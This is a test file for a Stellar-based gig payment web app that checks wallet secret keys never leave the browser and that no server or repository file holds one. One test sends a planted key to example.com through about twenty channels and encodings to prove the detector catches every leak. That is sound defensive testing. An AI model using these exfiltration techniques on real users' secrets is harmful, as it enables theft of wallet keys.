import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { act, fireEvent, render, screen, waitFor } from '@testing-library/react';
import { MemoryRouter } from 'react-router-dom';
import { Keypair, StrKey } from '@stellar/stellar-sdk';
import { V2_CONTRACT } from './helpers/signingFixtures';
import { createFakeTestnet } from './helpers/fakeTestnet';
import { findLeaks, recordEverythingSent, secretKeyForms, textForms } from './helpers/everythingSent';

// Sprint 2 D2: proves that a practice wallet's secret key never leaves the browser. The real app, Stellar client and
// Supabase client run against an in-memory Testnet while everything the page sends is recorded and searched.

const PASSWORD = 'correct horse battery';
const userFor = (role) => ({ id: '11111111-1111-4111-8111-111111111111', email: 'tester@example.com', user_metadata: { role } });

let network;
let recorder;
let auth;
let payments;
let backupFile;

const openApp = async (role) => {
  const user = userFor(role);
  network = createFakeTestnet({ user, role });
  recorder = recordEverythingSent(network.respond);
  const expiresAt = Math.floor(Date.now() / 1000) + 3600;
  const part = (value) => Buffer.from(JSON.stringify(value)).toString('base64url');
  localStorage.setItem('sb-localhost-auth-token', JSON.stringify({
    access_token: `${part({ alg: 'HS256' })}.${part({ sub: user.id, exp: expiresAt })}.c2ln`,
    refresh_token: 'test',
    token_type: 'bearer',
    expires_in: 3600,
    expires_at: expiresAt,
    user,
  }));

  const { AuthProvider, useAuth } = await import('../context/AuthContext.jsx');
  const { ToastProvider } = await import('../context/ToastContext.jsx');
  const { TaskProvider, useTasks } = await import('../context/TaskContext.jsx');
  const { default: Navbar } = await import('../components/Navbar.jsx');
  const { default: SigningConfirmationModal } = await import('../components/SigningConfirmationModal.jsx');
  const Probe = () => {
    auth = useAuth();
    payments = useTasks();
    return null;
  };
  render(
    <MemoryRouter initialEntries={[`/${role}`]}>
      <AuthProvider>
        <ToastProvider>
          <TaskProvider>
            <Navbar />
            <SigningConfirmationModal />
            <Probe />
          </TaskProvider>
        </ToastProvider>
      </AuthProvider>
    </MemoryRouter>
  );
  await screen.findByRole('button', { name: /Sign Out/ });
  await act(async () => { await auth.connectTesterWallet(role, { startNew: true }); });
  return localStorage.getItem(`gigpay_ephemeral_seckey:${user.id}`);
};

const click = (name) => fireEvent.click(screen.getByRole('button', { name }));
const type = (label, value) => fireEvent.change(screen.getByLabelText(label), { target: { value } });

/** Runs a payment step and presses "Continue and sign" on the confirmation screen, as a person would. */
const sign = async (step) => {
  let result;
  await act(async () => { result = step(); });
  fireEvent.click(await screen.findByRole('button', { name: 'Continue and sign' }, { timeout: 5000 }));
  await act(async () => { await result; });
};
const openWalletSettings = async () => {
  fireEvent.click(screen.getAllByRole('button', { name: /Testnet/ })[0]);
  fireEvent.click(await screen.findByRole('button', { name: /Back up, restore or delete/ }));
};
const saveBackup = async () => {
  type(/^Backup password/, PASSWORD);
  type('Type it again', PASSWORD);
  click('Download backup file');
  fireEvent.click(await screen.findByRole('button', { name: "I've saved the file" }, { timeout: 8000 }));
};
const signedSteps = () => [...network.confirmed.values()].map(({ method }) => method);
const leaksOf = async (secretKey) => {
  await recorder.settled();
  return findLeaks(recorder.sent, {
    'secret key': secretKeyForms(secretKey),
    'backup password': textForms(PASSWORD),
    'backup file': backupFile ? [...textForms(backupFile), JSON.parse(backupFile).ciphertextB64] : [],
  });
};

beforeEach(() => {
  vi.resetModules();
  vi.stubEnv('VITE_OFFLINE_DEMO', 'false');
  localStorage.clear();
  sessionStorage.clear();
  backupFile = null;
  URL.createObjectURL = vi.fn((blob) => {
    const reader = new FileReader();
    reader.onload = () => { backupFile = reader.result; };
    reader.readAsText(blob);
    return 'blob:backup';
  });
  URL.revokeObjectURL = vi.fn();
  vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
});

afterEach(() => {
  recorder?.restore();
  recorder = null;
  vi.unstubAllEnvs();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
  localStorage.clear();
  sessionStorage.clear();
});

describe('No secret key ever leaves the browser', () => {
  it('client: create a wallet, lock, release, back up, reveal, delete and restore', async () => {
    const secretKey = await openApp('client');
    expect(StrKey.isValidEd25519SecretSeed(secretKey)).toBe(true);

    await sign(() => payments.addTask({ title: 'Logo design', amount: '5', freelancer_wallet: Keypair.random().publicKey() }));
    const [row] = network.rows;
    const escrow = network.escrows.get(7);
    Object.assign(escrow, { status: 2, proof: 'ab'.repeat(32) });
    await sign(() => payments.updateTaskStatus(row.id, 'Completed', false, { expectedProofHash: escrow.proof }));
    expect(signedSteps()).toEqual(['fund_task', 'approve_task']);

    await openWalletSettings();
    fireEvent.click(await screen.findByRole('button', { name: /^Back up/ }));
    click(/Show secret key/);
    expect(screen.getByTestId('practice-secret-key')).toHaveTextContent(secretKey);
    await saveBackup();
    await openWalletSettings();
    fireEvent.click(await screen.findByRole('button', { name: /^Delete/ }));
    fireEvent.change(await screen.findByLabelText(/to confirm/), { target: { value: 'DELETE' } });
    click('Delete practice wallet');
    await waitFor(() => expect(JSON.stringify({ ...localStorage, ...sessionStorage })).not.toContain(secretKey));

    await act(async () => { await auth.restorePracticeWalletFromBackup(backupFile, PASSWORD); });
    expect(Object.values({ ...localStorage })).toContain(secretKey);

    expect(await leaksOf(secretKey)).toEqual([]);
    // The check means something only if the app's real traffic was recorded.
    const recorded = recorder.sent.map(({ text }) => text).join('\n');
    for (const expected of ['friendbot.stellar.org', 'horizon-testnet.stellar.org', '"sendTransaction"', '/rest/v1/tasks', 'phx_join']) {
      expect(recorded).toContain(expected);
    }
    expect(new Set(recorder.sent.map(({ channel }) => channel))).toEqual(new Set(['fetch', 'websocket', 'other tabs']));
  }, 40000);

  it('freelancer: create a wallet, accept, submit work, then sign out and clear it', async () => {
    const secretKey = await openApp('freelancer');
    const wallet = Keypair.fromSecret(secretKey).publicKey();
    const client = Keypair.random().publicKey();
    network.escrows.set(7, { id: 7, client, freelancer: wallet, units: 50000000n, status: 0, proof: null });
    network.rows.push({
      id: '22222222-2222-4222-8222-222222222222',
      title: 'Logo design',
      amount: '5',
      status: 'Available',
      client_wallet: client,
      freelancer_wallet: wallet,
      contract_id: V2_CONTRACT,
      on_chain_task_id: 7,
      tx_hash: 'cd'.repeat(32),
      created_at: new Date().toISOString(),
    });
    await act(async () => { await payments.refreshTasks(); });
    await waitFor(() => expect(payments.tasks).toHaveLength(1));

    const [{ id }] = network.rows;
    // Sprint 2 D3: when GigPay can't save whose accept this is, the signed transaction is never sent.
    network.isCopyJobDown = true;
    let refusal;
    await sign(() => payments.updateTaskStatus(id, 'In Progress', true).catch((err) => { refusal = err; }));
    expect(refusal.message).toMatch(/nothing was sent/);
    expect(signedSteps()).toEqual([]);
    expect(payments.tasks[0]).toMatchObject({ status: 'Available' });
    expect(payments.tasks[0].freelancer_id).toBeFalsy();

    network.isCopyJobDown = false;
    await sign(() => payments.updateTaskStatus(id, 'In Progress', true));
    expect(network.rows[0]).toMatchObject({ status: 'In Progress', freelancer_id: userFor('freelancer').id });
    await sign(() => payments.submitProofOfWork(id, { githubPrUrl: 'https://example.com/work', notes: 'Done' }));
    expect(signedSteps()).toEqual(['accept_task', 'submit_work']);
    expect(network.rows[0]).toMatchObject({ status: 'Under Review', github_pr_url: 'https://example.com/work' });
    await recorder.settled();
    const lastOf = (text) => recorder.sent.findLastIndex((entry) => entry.text.includes(text));
    const firstSend = recorder.sent.findIndex((entry) => entry.text.includes('"sendTransaction"'));
    expect(lastOf('signedAccept')).toBeGreaterThan(-1);
    expect(lastOf('signedAccept')).toBeLessThan(firstSend);

    click(/Sign Out/);
    fireEvent.click(await screen.findByRole('button', { name: /Back up first/ }));
    await saveBackup();
    fireEvent.click(await screen.findByRole('button', { name: 'Sign out and clear' }));
    await waitFor(() => expect(JSON.stringify({ ...localStorage, ...sessionStorage })).not.toContain(secretKey));

    expect(await leaksOf(secretKey)).toEqual([]);
    expect(recorder.sent.length).toBeGreaterThan(10);
  }, 40000);

  it('catches a planted key in every form and on every way out', async () => {
    const secretKey = Keypair.random().secret();
    const forms = { 'secret key': secretKeyForms(secretKey), 'backup password': textForms(PASSWORD) };
    recorder = recordEverythingSent(() => new Response('{}'));
    const seed = Buffer.from(StrKey.decodeEd25519SecretSeed(secretKey));
    const url = 'https://example.com/';
    const ways = {
      'fetch address': () => fetch(`${url}?k=${secretKey}`),
      'fetch header': () => fetch(url, { headers: { 'x-note': secretKey } }),
      'fetch request object': () => fetch(new Request(url, { method: 'POST', body: secretKey })),
      'text body': () => fetch(url, { method: 'POST', body: JSON.stringify({ note: secretKey }) }),
      'hex': () => fetch(url, { method: 'POST', body: seed.toString('hex') }),
      'raw bytes': () => fetch(url, { method: 'POST', body: new Uint8Array(seed) }),
      'number list': () => fetch(url, { method: 'POST', body: JSON.stringify([...seed]) }),
      'base64': () => fetch(url, { method: 'POST', body: Buffer.from(secretKey).toString('base64') }),
      'base64 inside other data': () => fetch(url, { method: 'POST', body: Buffer.concat([Buffer.from('v'), seed, Buffer.from('end')]).toString('base64') }),
      'base64url inside other data': () => fetch(url, { method: 'POST', body: Buffer.concat([Buffer.from('v2'), seed, Buffer.from('end')]).toString('base64url') }),
      'form data': () => { const form = new FormData(); form.set('k', secretKey); return fetch(url, { method: 'POST', body: form }); },
      'password in an address': () => fetch(`${url}?p=${encodeURIComponent(PASSWORD)}`),
      'xhr': () => { const xhr = new XMLHttpRequest(); xhr.open('POST', url); xhr.send(secretKey); },
      'websocket': () => new WebSocket('wss://example.com').send(secretKey),
      'eventsource': () => new EventSource(`${url}?k=${secretKey}`),
      'beacon': () => navigator.sendBeacon(url, secretKey),
      'share': () => navigator.share({ text: secretKey }),
      'other tabs': () => new BroadcastChannel('x').postMessage({ secretKey }),
      'other windows': () => window.postMessage({ secretKey }, '*'),
      'new window': () => window.open(`${url}?k=${secretKey}`),
      'image': () => { new Image().src = `${url}?k=${secretKey}`; },
    };
    for (const [name, send] of Object.entries(ways)) {
      recorder.sent.length = 0;
      await send();
      await recorder.settled();
      expect(findLeaks(recorder.sent, forms), name).toHaveLength(1);
    }

    recorder.sent.length = 0;
    await fetch(url, { method: 'POST', body: Keypair.fromSecret(secretKey).publicKey() });
    await recorder.settled();
    expect(findLeaks(recorder.sent, forms), 'a public address is not a leak').toEqual([]);
  });
});

describe('No server or repository holds a secret key', () => {
  const root = path.resolve(import.meta.dirname, '../..');
  const files = execFileSync('git', ['ls-files', '-z', '--cached', '--others', '--exclude-standard'], { cwd: root, encoding: 'utf8', maxBuffer: 1 << 26 })
    .split('\0')
    .filter((file) => file && fs.existsSync(path.join(root, file)) && !/\.(png|jpe?g|gif|webp|ico|woff2?|wasm|pdf|mp4|zip|tgz)$/i.test(file));
  const read = (file) => fs.readFileSync(path.join(root, file), 'utf8');
  const validSecretKeys = (text) => (text.match(/S[A-Z2-7]{55}/g) || []).filter((key) => StrKey.isValidEd25519SecretSeed(key));

  it('no file in the repository contains a working Stellar secret key', () => {
    expect(files.length).toBeGreaterThan(100);
    expect(validSecretKeys(`x = "${Keypair.random().secret()}"`)).toHaveLength(1);
    expect(files.filter((file) => validSecretKeys(read(file)).length > 0)).toEqual([]);
  });

  it('no server code can sign for Stellar, and the funding key is removed for good', () => {
    const server = files.filter((file) => /^(supabase|api)\//.test(file));
    // Checking a signature is allowed: Keypair.fromPublicKey(...).verify(hash, sig.signature()). Making one isn't.
    const signing = /fromSecret|new Keypair|Keypair\s*\.(?!fromPublicKey\()|Keypair\s+as|new TransactionBuilder|\.sign(?!ature\(\))\w*\(|(send|simulate|prepare)Transaction|vault\.create_secret/;
    for (const makesSignatures of ['Keypair.random()', 'Keypair.master(x)', 'new Keypair(x)', 'tx.sign(k)', 'k.signDecorated(h)', 'tx.signHashX(p)']) {
      expect(makesSignatures).toMatch(signing);
    }
    expect(server.filter((file) => signing.test(read(file)))).toEqual([]);

    // The copy job (Sprint 2 D3) reads the contracts: one file, and only with these read-only Stellar RPC methods.
    const job = 'supabase/functions/copy-escrow-status';
    const usesStellar = (file) => /stellar-(sdk|base)|soroban-rpc/.test(read(file));
    expect(server.filter(usesStellar).sort()).toEqual([`${job}/deno.json`, `${job}/stellarReader.js`]);
    const rpcMethods = [...read(`${job}/stellarReader.js`).matchAll(/\bcall\('(\w+)'/g)].map((found) => found[1]);
    expect([...new Set(rpcMethods)].sort()).toEqual(['getEvents', 'getHealth', 'getLedgerEntries', 'getTransaction']);

    const removal = 'supabase/migrations/20261224090000_remove_practice_wallet_funding_pool.sql';
    expect(server).toContain(removal);
    const later = server.filter((file) => file > removal && file.startsWith('supabase/migrations/'));
    expect(later.filter((file) => /decrypted_secrets|pool_secret/.test(read(file)))).toEqual([]);
    // The app calls one server function. It sends a payment's id with a public transaction hash, or with the signed
    // accept_task that goes to Stellar right after. Neither holds a secret key.
    expect(files.filter((file) => file.startsWith('src/') && !file.includes('__tests__') && /functions\s*\.\s*invoke\(/.test(read(file))))
      .toEqual(['src/lib/chainCopy.js']);
    expect(read('src/lib/chainCopy.js').match(/askCopyJob\(.*\);/g)).toEqual([
      'askCopyJob({ taskId, ...(isConfirmedTxHash(txHash) ? { txHash } : {}) });',
      'askCopyJob({ taskId, signedAccept });',
    ]);
  });
});
